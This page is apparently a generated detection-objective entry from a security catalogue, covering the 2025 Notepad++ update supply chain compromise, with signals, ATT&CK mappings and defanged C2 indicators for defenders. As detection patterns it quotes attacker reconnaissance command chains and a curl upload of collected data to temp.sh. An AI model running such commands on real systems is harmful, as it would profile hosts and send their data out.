[Catalogue](../README.md) / [Detection objectives](README.md)

# Detect Notepad++ Supply Chain Compromise Activity

*Detection objective · `objective::1.0` · version 1 · modified 2026-02-09 · TLP:CLEAR*

This detection objective addresses the sophisticated supply chain compromise
of Notepad++ update infrastructure that occurred between July and October 2025,
affecting organizations across multiple sectors and geographic regions.

The attack involved compromised update servers distributing malicious NSIS
installers through the legitimate GUP.exe updater, deploying three distinct
infection chains with varying execution techniques including ProShow vulnerability
exploitation, Lua interpreter abuse, and DLL side-loading.

Detection focuses on identifying the characteristic behaviors across all infection
chains: suspicious NSIS installer execution from update processes, system
reconnaissance command sequences, data exfiltration to legitimate web services
(temp.sh), abuse of legitimate executables for malicious code execution, and
communication with known Cobalt Strike C2 infrastructure.

Due to the critical nature of supply chain attacks and their potential for
widespread impact, this objective is assigned Critical priority with High
investment requirements for comprehensive detection coverage.

| Property | Value |
| --- | --- |
| Priority | Critical |
| Type | Threat |
| Composition | Combined |
| Investment | Significant |
| Threats addressed | [Notepad++ supply chain attack](../threats/notepad-supply-chain-attack.md)<br>[Malicious NSIS installer deployment](../threats/malicious-nsis-installer-deployment.md)<br>[ProShow vulnerability exploitation for payload delivery](../threats/proshow-vulnerability-exploitation-for-payload-delivery.md)<br>[Lua interpreter shellcode execution](../threats/lua-interpreter-shellcode-execution.md)<br>[Chrysalis backdoor deployment via DLL sideloading](../threats/chrysalis-backdoor-deployment-via-dll-sideloading.md)<br>[Cobalt Strike Beacon deployment via Metasploit downloader](../threats/cobalt-strike-beacon-deployment-via-metasploit-downloader.md)<br>[System reconnaissance via shell commands in supply chain attack](../threats/system-reconnaissance-via-shell-commands-in-supply-chain-attack.md)<br>[LOLC2 service abuse via temp.sh](../threats/lolc2-service-abuse-via-temp-sh.md)<br>[Registry autorun persistence from temporary folders](../threats/registry-autorun-persistence-from-temporary-folders.md) |
| Signals | 5 signals |
| Detection rules | 0 rules |
| ATT&CK | [`T1195.002`](https://attack.mitre.org/techniques/T1195/002) Supply Chain Compromise: Compromise Software Supply Chain<br>[`T1082`](https://attack.mitre.org/techniques/T1082) System Information Discovery<br>[`T1033`](https://attack.mitre.org/techniques/T1033) System Owner/User Discovery<br>[`T1057`](https://attack.mitre.org/techniques/T1057) Process Discovery<br>[`T1049`](https://attack.mitre.org/techniques/T1049) System Network Connections Discovery<br>[`T1574`](https://attack.mitre.org/techniques/T1574) Hijack Execution Flow<br>[`T1203`](https://attack.mitre.org/techniques/T1203) Exploitation for Client Execution<br>[`T1105`](https://attack.mitre.org/techniques/T1105) Ingress Tool Transfer<br>[`T1071.001`](https://attack.mitre.org/techniques/T1071/001) Application Layer Protocol: Web Protocols<br>[`T1567`](https://attack.mitre.org/techniques/T1567) Exfiltration Over Web Service |

> [!WARNING]
> 5 of 5 signals have no implementing rule yet: *NSIS Installer Deployment from Notepad++ Updater*, *System Reconnaissance Commands Following Software Update*, *Data Exfiltration to temp.sh Web Service*, *Suspicious DLL Side-Loading and Exploit-Based Execution*, *Cobalt Strike Beacon C2 Communication*.

**On this page:** [Composition](#composition) · [Threats addressed](#threats-addressed) · [Signals](#signals) · [ATT&CK techniques](#attck-techniques) · [Detection coverage](#detection-coverage) · [References](#references) · [Metadata](#metadata)

## Composition

**Combined**: All signals triggered for any entity can be grouped in a single signal. This may be extremely useful to identify pan-environment compromises.

The detection strategy employs correlation across multiple behavioral signals
to identify Notepad++ supply chain compromise activity while minimizing false
positives from legitimate software operations.

Primary detection approach focuses on:

1. **Initial Delivery Indicators**: Monitoring NSIS installer behavior launched
   from Notepad++ update components (GUP.exe), including temporary directory
   creation patterns and installer execution from unusual locations.

2. **Discovery Phase Correlation**: Detecting sequences of system reconnaissance
   commands (whoami, tasklist, systeminfo, netstat) executed in close temporal
   proximity, particularly when originating from unusual parent processes or
   AppData subdirectories.

3. **Exfiltration Detection**: Identifying data uploads to temp.sh service and
   monitoring for suspicious User-Agent header patterns that may encode URLs
   to exfiltrated data.

4. **Execution Technique Indicators**: Detecting abuse of legitimate software
   (ProShow.exe, Lua interpreters, BluetoothService.exe) loaded from unusual
   AppData locations with suspicious accompanying files (load, alien.ini, log.dll).

5. **C2 Communication**: Network-based detection of communication with known
   malicious infrastructure domains and IP addresses associated with Cobalt
   Strike beacons.

Correlation rules should combine multiple signals across different attack phases
to achieve high-fidelity detection. For example, NSIS installer execution from
GUP.exe followed within 30 minutes by reconnaissance commands and data exfiltration
to temp.sh provides strong indicator of compromise.

The strategy balances host-based behavioral detection with network-based IOC
matching to provide defense-in-depth coverage across the attack lifecycle.

## Threats addressed

| Threat vector | Criticality | Kill chain |
| --- | --- | --- |
| [Notepad++ supply chain attack](../threats/notepad-supply-chain-attack.md) | Severe | Delivery |
| [Malicious NSIS installer deployment](../threats/malicious-nsis-installer-deployment.md) | High | Execution |
| [ProShow vulnerability exploitation for payload delivery](../threats/proshow-vulnerability-exploitation-for-payload-delivery.md) | High | Exploitation |
| [Lua interpreter shellcode execution](../threats/lua-interpreter-shellcode-execution.md) | High | Execution |
| [Chrysalis backdoor deployment via DLL sideloading](../threats/chrysalis-backdoor-deployment-via-dll-sideloading.md) | Severe | Exploitation |
| [Cobalt Strike Beacon deployment via Metasploit downloader](../threats/cobalt-strike-beacon-deployment-via-metasploit-downloader.md) | Severe | Command & Control |
| [System reconnaissance via shell commands in supply chain attack](../threats/system-reconnaissance-via-shell-commands-in-supply-chain-attack.md) | Medium | Reconnaissance |
| [LOLC2 service abuse via temp.sh](../threats/lolc2-service-abuse-via-temp-sh.md) | Medium | Command & Control |
| [Registry autorun persistence from temporary folders](../threats/registry-autorun-persistence-from-temporary-folders.md) | High | Persistence |

## Signals

| Signal | Severity | Methodology | Effort | Rules | Platforms and status |
| --- | --- | --- | --- | --- | --- |
| [NSIS Installer Deployment from Notepad++ Updater](#nsis-installer-deployment-from-notepad-updater) | High | Pattern Matching | 2 | *None yet* | - |
| [System Reconnaissance Commands Following Software Update](#system-reconnaissance-commands-following-software-update) | Medium | Behavioural | 3 | *None yet* | - |
| [Data Exfiltration to temp.sh Web Service](#data-exfiltration-to-tempsh-web-service) | High | Pattern Matching | 2 | *None yet* | - |
| [Suspicious DLL Side-Loading and Exploit-Based Execution](#suspicious-dll-side-loading-and-exploit-based-execution) | High | Pattern Matching | 3 | *None yet* | - |
| [Cobalt Strike Beacon C2 Communication](#cobalt-strike-beacon-c2-communication) | Critical | Pattern Matching | 2 | *None yet* | - |

### NSIS Installer Deployment from Notepad++ Updater

Detects the execution of NSIS (Nullsoft Scriptable Install System) installers
launched by GUP.exe, the legitimate Notepad++ update component. The malicious
update payloads are NSIS installers ranging from 140KB to 1MB that create
temporary directories and deploy malicious components.

Detection focuses on:
- GUP.exe spawning processes that create or access NSIS temporary directories
  (typically named $PLUGINSDIR or ns.tmp)
- Execution of update.exe, install.exe, or AutoUpdater.exe from unusual locations
- NSIS installer execution that subsequently creates suspicious subdirectories
  in %APPDATA% (ProShow, Adobe\Scripts, Bluetooth)
- File writes to these directories including executable files and supporting
  payloads (load, alien.ini, log.dll, etc.)

This signal provides early detection at the initial deployment phase before
reconnaissance or C2 establishment occurs.

- **Data:** Partial. - Process execution logs with parent-child relationships - Process command line arguments - File creation events in user AppData directories - NSIS installer detection (process name patterns, file signatures) Preferred log sources: - Sysmon Event IDs 1 (Process Create), 11 (File Create) - EDR process telemetry - Windows Event ID 4688 (Process Creation) with command line logging enabled
- **Entities:** Process, Command Line, File, Hostname
- **Implemented by:** *no rule yet*
- **UUID:** `8d4f6b2e-9c7a-4e1f-8b3d-6a9c5e7f2b4d`

### System Reconnaissance Commands Following Software Update

Detects sequences of system reconnaissance commands characteristic of the
Notepad++ supply chain attack discovery phase. Attackers executed combinations
of whoami, tasklist, systeminfo, and netstat -ano commands to profile victim
systems.

Detection criteria:
- Execution of 2 or more discovery commands within a 5-minute window
- Commands launched from suspicious parent processes or unusual working directories
- Specific command patterns observed in attack:
  * "cmd /c whoami&&tasklist > 1.txt" (Chain #1)
  * "cmd /c whoami&&tasklist&&systeminfo&&netstat -ano > a.txt" (Chain #2)
- Output redirection to files in suspicious AppData subdirectories:
  * %appdata%\ProShow\
  * %APPDATA%\Adobe\Scripts\
  * %appdata%\Bluetooth\

Behavioral correlation should consider:
- Temporal proximity to NSIS installer execution
- Parent process legitimacy (suspicious if from AppData)
- Working directory location
- Output file naming patterns (1.txt, a.txt)

- **Data:** Complete. - Process execution logs with command line arguments - Process parent-child relationships - Process working directory information - File creation events for output files - Temporal correlation capability (sliding time windows) Preferred log sources: - Sysmon Event ID 1 (Process Create) with command line - EDR process telemetry - Windows Event ID 4688 with command line auditing - PowerShell Script Block Logging (if PowerShell variants used)
- **Entities:** Process, Command Line, File, Hostname, User
- **Implemented by:** *no rule yet*
- **UUID:** `2f7c9b4e-8d3a-4e6f-9b1c-7a5d8e2f4b6c`

### Data Exfiltration to temp.sh Web Service

Detects data exfiltration to the temp.sh temporary file sharing service,
used by attackers to stage reconnaissance data and avoid direct C2 communication.
The technique involves uploading system information to temp.sh and transmitting
the resulting URL to C2 infrastructure via User-Agent headers.

Detection approaches:

Network-based:
- DNS queries for temp.sh or temp[.]sh domain
- HTTP/HTTPS POST requests to temp.sh with file upload content
- Outbound connections to temp.sh IP addresses
- Suspicious User-Agent headers containing temp.sh URLs
  (e.g., "Mozilla/5.0 (https://temp.sh/xxxxx)")

Host-based:
- Execution of curl.exe or similar HTTP tools with temp.sh in arguments
- Command lines containing: "curl", "temp.sh", and file paths
- Example: "curl -F file=@1.txt https://temp.sh"

Context enrichment:
- Temporal correlation with reconnaissance command execution
- Source file locations in suspicious AppData subdirectories
- Parent process analysis (suspicious if from AppData executables)

This signal is high severity due to confirmed data exfiltration activity
and direct linkage to the attack campaign.

- **Data:** Partial. - DNS query logs - HTTP/HTTPS proxy logs with URL and User-Agent headers - Network connection logs - Process execution logs with command line arguments - EDR network telemetry Preferred log sources: - DNS server logs or endpoint DNS query logs - Web proxy logs (Zscaler, Palo Alto, etc.) - Firewall logs with HTTPS inspection - Sysmon Event ID 1 (Process Create) and Event ID 3 (Network Connection) - EDR network telemetry
- **Entities:** Domain, URL, IP Address, Process, Hostname
- **Implemented by:** *no rule yet*
- **UUID:** `6c9f3e7b-4d2a-4e8f-9b6d-3a7c5e1f8b4d`

### Suspicious DLL Side-Loading and Exploit-Based Execution

Detects malicious execution via legitimate software abuse, including DLL
side-loading and exploitation of vulnerable legitimate executables. The
Notepad++ campaign employed three distinct execution techniques across
infection chains.

Detection signatures:

1. **ProShow Exploitation (Chain #1)**:
   - ProShow.exe execution from %appdata%\ProShow\
   - Presence of "load" file (no extension) in same directory
   - ProShow.exe not in legitimate program installation paths

2. **Lua Interpreter Abuse (Chain #2)**:
   - lua.exe or script.exe execution from %APPDATA%\Adobe\Scripts\
   - Presence of alien.ini file (compiled Lua script)
   - API call patterns: EnumWindowStationsW invoked by Lua interpreter
   - Memory allocation patterns consistent with shellcode loading

3. **BluetoothService DLL Side-Loading (Chain #3)**:
   - BluetoothService.exe execution from %appdata%\Bluetooth\
   - log.dll loaded from same directory (not from System32)
   - Presence of "BluetoothService" file without extension (encrypted payload)
   - Unsigned or suspicious DLL loaded by signed executable

Common indicators across all techniques:
- Legitimate executables running from unusual AppData subdirectories
- Accompanying suspicious files (load, alien.ini, log.dll, encrypted payloads)
- Process creation from AppData locations not typical for legitimate software
- Module load events showing DLLs loaded from non-standard paths

High severity due to active exploitation and malicious code execution.

- **Data:** Partial. - Process execution logs with full file paths - DLL/module load events - File creation events in AppData directories - Image signature verification logs - API call monitoring (for advanced detection) - Memory allocation events (EDR-specific) Preferred log sources: - Sysmon Event ID 1 (Process Create), Event ID 7 (Image/DLL Load), Event ID 11 (File Create) - EDR process and module loading telemetry - Windows Event ID 4688 (Process Creation) - Windows Defender ATP / Microsoft Defender for Endpoint
- **Entities:** Process, File, Software, Hostname
- **Implemented by:** *no rule yet*
- **UUID:** `4e7b9d3f-6c2a-4e8f-9b1d-7a5c8e3f6b2d`

### Cobalt Strike Beacon C2 Communication

Detects network communication to known Cobalt Strike C2 infrastructure
associated with the Notepad++ supply chain campaign. All observed infection
chains ultimately deployed Cobalt Strike Beacon as the primary post-compromise
C2 implant.

Network indicators:

**Known C2 Domains**:
- cdncheck.it[.]com (Chain #1, July-August 2025)
- self-dns.it[.]com (Chain #2, September-October 2025)
- safe-dns.it[.]com (Chain #2, September-October 2025)
- api.wiresguard[.]com (Chain #3, October 2025)
- api.skycloudcenter[.]com (observed in later variants)

**Download Infrastructure IPs**:
- 45.77.31[.]210 (Cobalt Strike download: /users/admin)
- 45.76.155[.]202 (update.exe distribution)
- 45.32.144[.]255 (update.exe distribution)
- 95.179.213[.]0 (update.exe, install.exe, AutoUpdater.exe)

Detection criteria:
- DNS queries or resolutions for listed domains
- Outbound HTTPS (443) connections to listed domains/IPs
- HTTP GET requests to paths like /users/admin or /update/*
- TLS SNI fields matching C2 domains
- Beacon-like traffic patterns: periodic HTTPS requests with consistent intervals

**Behavioral indicators**:
- Regular HTTPS beaconing from endpoints at fixed intervals (jitter may be present)
- Outbound connections to domains mimicking legitimate services (CDN, DNS, VPN)
- POST requests with encrypted payloads following GET requests
- Network activity from processes executing from AppData directories

**Configuration artifacts**:
- XOR-encrypted Cobalt Strike configuration with key "CRAZY"
- Memory strings matching listed domains in suspicious processes

Critical severity due to confirmed C2 channel establishment indicating
active compromise and ongoing threat actor access to the environment.

- **Data:** Complete. - DNS query logs with timestamps - Network connection logs (firewall, proxy, NGFW) - HTTP/HTTPS logs with URLs and TLS SNI information - NetFlow or connection metadata for beacon detection - EDR network telemetry - IDS/IPS logs - TLS certificate inspection logs Preferred log sources: - DNS server logs or endpoint DNS query logs - Firewall logs (Palo Alto, Fortinet, Cisco ASA/FTD) - Web proxy logs with HTTPS inspection - Zeek/Bro network security monitor - Sysmon Event ID 3 (Network Connection) - IDS/IPS alerts (Snort, Suricata)
- **Entities:** Domain, IP Address, URL, Network Connection, Process, Hostname
- **Implemented by:** *no rule yet*
- **UUID:** `9b6e4d8f-7c3a-4e2f-8b1d-6a9c5e7f3b4d`

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1195.002`](https://attack.mitre.org/techniques/T1195/002) | Supply Chain Compromise: Compromise Software Supply Chain | Initial Access | [Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may manipulate application software prior to receipt by a final consumer for the purpose of data or system compromise. |
| [`T1203`](https://attack.mitre.org/techniques/T1203) | Exploitation for Client Execution | Execution | *No rule* | Adversaries may exploit software vulnerabilities in client applications to execute code. |
| [`T1574`](https://attack.mitre.org/techniques/T1574) | Hijack Execution Flow | Execution, Stealth | *No rule* | Adversaries may execute their own malicious payloads by hijacking the way operating systems run programs. |
| [`T1033`](https://attack.mitre.org/techniques/T1033) | System Owner/User Discovery | Discovery | *No rule* | Adversaries may attempt to identify the primary user, currently logged in user, set of users that commonly uses a system, or whether a user is actively using the system. |
| [`T1049`](https://attack.mitre.org/techniques/T1049) | System Network Connections Discovery | Discovery | *No rule* | Adversaries may attempt to get a listing of network connections to or from the compromised system they are currently accessing or from remote systems by querying for information over the network. |
| [`T1057`](https://attack.mitre.org/techniques/T1057) | Process Discovery | Discovery | *No rule* | Adversaries may attempt to get information about running processes on a system. |
| [`T1082`](https://attack.mitre.org/techniques/T1082) | System Information Discovery | Discovery | *No rule* | An adversary may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, service packs, and architecture. |
| [`T1071.001`](https://attack.mitre.org/techniques/T1071/001) | Application Layer Protocol: Web Protocols | Command and Control | [Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may communicate using application layer protocols associated with web traffic to avoid detection/network filtering by blending in with existing traffic. |
| [`T1105`](https://attack.mitre.org/techniques/T1105) | Ingress Tool Transfer | Command and Control | *No rule* | Adversaries may transfer tools or other files from an external system into a compromised environment. |
| [`T1567`](https://attack.mitre.org/techniques/T1567) | Exfiltration Over Web Service | Exfiltration | [Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may use an existing, legitimate external Web service to exfiltrate data rather than their primary command and control channel. |

## Detection coverage

```mermaid
flowchart LR
    accTitle: Detection coverage of Detect Notepad++ Supply Chain Compromise Activity
    accDescr: Threat vectors on the left are detected by the objectives, signals and rules to their right.
    subgraph lane1["Threat vectors"]
        thr1{{"Notepad++ supply chain<br>attack"}}
        thr2{{"Malicious NSIS installer<br>deployment"}}
        thr3{{"ProShow vulnerability<br>exploitation for payload<br>delivery"}}
        thr4{{"Lua interpreter shellcode<br>execution"}}
        thr5{{"Chrysalis backdoor<br>deployment via DLL<br>sideloading"}}
        thr6{{"Cobalt Strike Beacon<br>deployment via Metasploit<br>downloader"}}
        thr7{{"System reconnaissance via<br>shell commands in supply<br>chain attack"}}
        thr8{{"LOLC2 service abuse via<br>temp.sh"}}
        thr9{{"Registry autorun<br>persistence from temporary<br>folders"}}
    end
    subgraph lane2["Detection objectives"]
        obj1(["Detect Notepad++ Supply<br>Chain Compromise Activity"])
    end
    subgraph lane3["Signals"]
        sig1(("NSIS Installer Deployment<br>from Notepad++ Updater"))
        sig2(("System Reconnaissance<br>Commands Following<br>Software Update"))
        sig3(("Data Exfiltration to<br>temp.sh Web Service"))
        sig4(("Suspicious DLL<br>Side-Loading and<br>Exploit-Based Execution"))
        sig5(("Cobalt Strike Beacon C2<br>Communication"))
    end
    thr1 --> obj1
    thr2 --> obj1
    thr3 --> obj1
    thr4 --> obj1
    thr5 --> obj1
    thr6 --> obj1
    thr7 --> obj1
    thr8 --> obj1
    thr9 --> obj1
    obj1 --> sig1
    obj1 --> sig2
    obj1 --> sig3
    obj1 --> sig4
    obj1 --> sig5
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef objective fill:#fff4e5,stroke:#b54708,color:#3d1d02
    classDef signal fill:#eaf2fd,stroke:#1d4ed8,color:#0b1f4d
    classDef focus stroke-width:3px
    class thr1,thr2,thr3,thr4,thr5,thr6,thr7,thr8,thr9 threat
    class obj1 objective
    class sig1,sig2,sig3,sig4,sig5 signal
    class obj1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; stadium = detection objective; circle = detection signal; bold outline = this page.

### Related objects

| Type | Object | Direction |
| --- | --- | --- |
| Threat | [Chrysalis backdoor deployment via DLL sideloading](../threats/chrysalis-backdoor-deployment-via-dll-sideloading.md) | Upstream |
| Threat | [Cobalt Strike Beacon deployment via Metasploit downloader](../threats/cobalt-strike-beacon-deployment-via-metasploit-downloader.md) | Upstream |
| Threat | [LOLC2 service abuse via temp.sh](../threats/lolc2-service-abuse-via-temp-sh.md) | Upstream |
| Threat | [Lua interpreter shellcode execution](../threats/lua-interpreter-shellcode-execution.md) | Upstream |
| Threat | [Malicious NSIS installer deployment](../threats/malicious-nsis-installer-deployment.md) | Upstream |
| Threat | [Notepad++ supply chain attack](../threats/notepad-supply-chain-attack.md) | Upstream |
| Threat | [ProShow vulnerability exploitation for payload delivery](../threats/proshow-vulnerability-exploitation-for-payload-delivery.md) | Upstream |
| Threat | [Registry autorun persistence from temporary folders](../threats/registry-autorun-persistence-from-temporary-folders.md) | Upstream |
| Threat | [System reconnaissance via shell commands in supply chain attack](../threats/system-reconnaissance-via-shell-commands-in-supply-chain-attack.md) | Upstream |
| Signal | [Cobalt Strike Beacon C2 Communication](detect-notepad-supply-chain-compromise-activity.md#cobalt-strike-beacon-c2-communication) | Downstream |
| Signal | [Data Exfiltration to temp.sh Web Service](detect-notepad-supply-chain-compromise-activity.md#data-exfiltration-to-tempsh-web-service) | Downstream |
| Signal | [NSIS Installer Deployment from Notepad++ Updater](detect-notepad-supply-chain-compromise-activity.md#nsis-installer-deployment-from-notepad-updater) | Downstream |
| Signal | [Suspicious DLL Side-Loading and Exploit-Based Execution](detect-notepad-supply-chain-compromise-activity.md#suspicious-dll-side-loading-and-exploit-based-execution) | Downstream |
| Signal | [System Reconnaissance Commands Following Software Update](detect-notepad-supply-chain-compromise-activity.md#system-reconnaissance-commands-following-software-update) | Downstream |

## References

| Kind | Key | Reference |
| --- | --- | --- |
| Public | 1 | [https://securelist.com/notepad-supply-chain-attack/115382/](https://securelist.com/notepad-supply-chain-attack/115382/) |
| Public | 2 | [https://www.rapid7.com/blog/post/2026/02/03/notepad-plus-plus-supply-chain-compromise/](https://www.rapid7.com/blog/post/2026/02/03/notepad-plus-plus-supply-chain-compromise/) |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `3e8b5d7f-9c2a-4f6e-8b1d-7a4c9e3f6b2d` |
| Schema | `objective::1.0` |
| Version | `1` |
| Created | `2026-02-09` |
| Modified | `2026-02-09` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
